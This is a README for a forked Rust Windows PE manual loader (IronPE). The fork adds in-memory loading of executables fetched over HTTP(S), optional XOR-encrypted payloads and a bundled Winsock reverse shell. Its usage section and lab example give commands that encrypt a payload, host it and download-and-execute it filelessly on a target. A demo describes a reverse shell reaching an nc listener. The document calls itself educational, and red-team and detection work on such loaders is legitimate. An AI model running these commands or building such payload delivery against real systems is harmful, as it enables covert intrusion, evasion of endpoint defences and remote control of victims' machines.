# IronPE — Windows PE manual loader, extended with remote fetching

A minimal Windows PE manual loader written in Rust (x86 + x64), created by [**ISSAC (iss4cf0ng)**](https://github.com/iss4cf0ng/IronPE). This fork, maintained by [@Knowntonone](https://github.com/Knowntonone), extends it with remote payload fetching.

## Features

**Core loader (ISSAC):**
- Manual PE loading: section mapping, base relocations, import resolution
- Execution transferred to the original entry point (OEP), fully in memory
- x86 and x64 PE support

**Fork additions (Knowntonone):**
- `--remote` — fetch a PE over HTTP(S) and manual-map it directly from memory (no disk touch)
- `--remote-enc <url> <key_hex>` — same, but the payload is single-byte XOR encrypted
- Automatic x86/x64 detection from the PE header before choosing a loader
- `custom_revshell/` — minimal custom Winsock reverse shell in C, used as the mapping test payload
- Icon embedding via `build.rs` + `winres`

## Requirements

- Windows 10 / 11
- Rust toolchain — MSVC (Visual Studio Build Tools) or MinGW (`rustup`)
- Python 3 — only for the encryption helper script

## Build

```bat
git clone https://github.com/Knowntonone/IronPE.git
cd IronPE
cargo build --release
```

(Upstream's `build.bat` also works.) Output: `target\release\IronPE.exe`

## Usage

```text
IronPE.exe --x86 <file>                 load a 32-bit PE from disk  (32-bit build only)
IronPE.exe --x64 <file>                 load a 64-bit PE from disk  (64-bit build only)
IronPE.exe --remote <url>               download a PE over HTTP(S) and load it from memory
IronPE.exe --remote-enc <url> <key_hex> download a XOR-encrypted PE, decrypt in memory, load
IronPE.exe --coffee                     upstream easter egg
```

An x64 PE can only be loaded by the x64 build and vice versa; `--remote` / `--remote-enc` detect the architecture from the header automatically and fail cleanly on a mismatch.

### Serving an encrypted payload (lab example)

```bash
# 1. XOR-encrypt any PE (key 0x77 here — must match the key passed to --remote-enc)
python custom_revshell/encrypt.py payload.exe payload.enc 77

# 2. Host it
python -m http.server 8080

# 3. Map it straight into memory on the target
IronPE.exe --remote-enc http://192.168.1.10:8080/payload.enc 77
```

## Demo

`--remote` mapping a payload straight from HTTP into memory while the custom Winsock reverse shell lands on a Kali `nc` listener:

![Remote fetch](assets/remote_fetch_revshell.png)

Interactive shell on the target — the payload never touched disk:

![Mapped shell](assets/mapped_shell_filesystem.png)

## Credits & license

All core loader work is by **[ISSAC (iss4cf0ng)](https://github.com/iss4cf0ng/IronPE)** (MIT — see LICENSE). Remote-fetching additions by [@Knowntonone](https://github.com/Knowntonone), same license.

## Disclaimer

Educational / research purposes only. Use only in authorized lab environments, on systems you own or have explicit written permission to test.
